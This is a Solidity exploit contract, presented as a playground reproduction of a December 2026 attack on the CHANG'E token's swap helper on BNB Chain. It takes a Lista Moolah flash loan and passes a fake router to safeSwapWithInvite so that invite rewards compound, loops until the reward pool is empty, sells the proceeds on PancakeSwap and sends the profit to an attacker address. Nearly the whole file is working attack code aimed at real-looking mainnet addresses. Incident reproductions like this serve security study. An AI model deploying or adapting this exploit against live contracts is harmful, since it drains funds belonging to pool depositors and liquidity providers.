// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-23 CHANG'E incident (BNB Chain).
// Same calls as the Foundry suite, with no cheats: a no-fee Lista Moolah flash
// loan supplies the 100 USDT working capital, so the contract starts empty and
// the USDT left after the loan is pulled back is the profit.
//
// safeSwapWithInvite trusts a caller-supplied router and pays invite rewards on
// the growth of the helper's own CHANG'E balance. The attacker points it at a
// router that does no swap but moves the attacker's own CHANG'E into the helper,
// so every call returns the CHANG'E less 0.3% and the reward pool tops it up 25%.
// Forty calls compound 99 USDT of CHANG'E into the pool's whole 2,011,912 CHANG'E,
// which is then sold into the CHANG'E/USDT pair for the profit.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface ISwapHelper {
    function safeSwapWithInvite(
        address router,
        address[] calldata path,
        uint256 amountIn,
        uint256 amountOutMin,
        uint256 unused,
        address to,
        uint256 deadline,
        address inviter
    ) external;
}

interface IRewardPool {
    function poolBalance() external view returns (uint256);
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant CHANGE = IERC20(0xe84D65CA1D85C6d0B5491712e4297C051CFB71bB);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    IPancakeRouter constant PANCAKE = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    ISwapHelper constant HELPER = ISwapHelper(0xcD0d033ca72be1C04A770Fe05E7B2b5dBdAF4345);
    IRewardPool constant REWARD_POOL = IRewardPool(0x4DdA929704E6af16AB8345487c8Ea5503fC9880f);

    uint256 constant LOAN = 100 ether;
    uint256 constant BUY_IN = 99 ether;

    FakeRouter immutable router;
    Inviter immutable inviter;

    constructor() {
        router = new FakeRouter();
        inviter = new Inviter();
    }

    function run() external payable {
        USDT.approve(address(PANCAKE), type(uint256).max);
        USDT.approve(address(HELPER), type(uint256).max);
        USDT.approve(address(MOOLAH), type(uint256).max); // Moolah pulls the loan back after the callback
        CHANGE.approve(address(PANCAKE), type(uint256).max);
        CHANGE.approve(address(router), type(uint256).max);
        MOOLAH.flashLoan(address(USDT), LOAN, "");
        uint256 profit = USDT.balanceOf(address(this));
        USDT.transfer(ATTACKER, profit);
    }

    function onMoolahFlashLoan(uint256, bytes calldata) external {
        require(msg.sender == address(MOOLAH), "sender");

        // 1. Buy CHANG'E with 99 USDT on PancakeSwap.
        swap(address(USDT), address(CHANGE), BUY_IN, address(this));

        // 2. Each call passes the attacker's own CHANG'E through the helper as a fake buy via a router
        //    that does no swap: it comes back less 0.3%, and the reward pool adds 5% for the buyer and
        //    20% for the inviter, so the balance compounds until the reward pool is empty.
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(USDT), address(CHANGE));
        while (REWARD_POOL.poolBalance() > 0) {
            HELPER.safeSwapWithInvite(address(router), path, 1, 0, 0, address(this), block.timestamp, address(inviter));
            inviter.sweep(CHANGE);
        }

        // 3. Sell all the CHANG'E into the pair; Moolah pulls the loan back after this returns.
        swap(address(CHANGE), address(USDT), CHANGE.balanceOf(address(this)), address(this));
    }

    function swap(address from, address to, uint256 amount, address receiver) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        PANCAKE.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, receiver, block.timestamp);
    }
}

// Stands in for a router: instead of swapping, moves its owner's whole path[1] balance to `to`.
contract FakeRouter {
    address immutable owner = msg.sender;

    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256,
        uint256,
        address[] calldata path,
        address to,
        uint256
    ) external {
        IERC20 token = IERC20(path[1]);
        token.transferFrom(owner, to, token.balanceOf(owner));
    }
}

// The inviter: hands the inviter reward back to the Exploit contract.
contract Inviter {
    address immutable owner = msg.sender;

    function sweep(IERC20 token) external {
        token.transfer(owner, token.balanceOf(address(this)));
    }
}
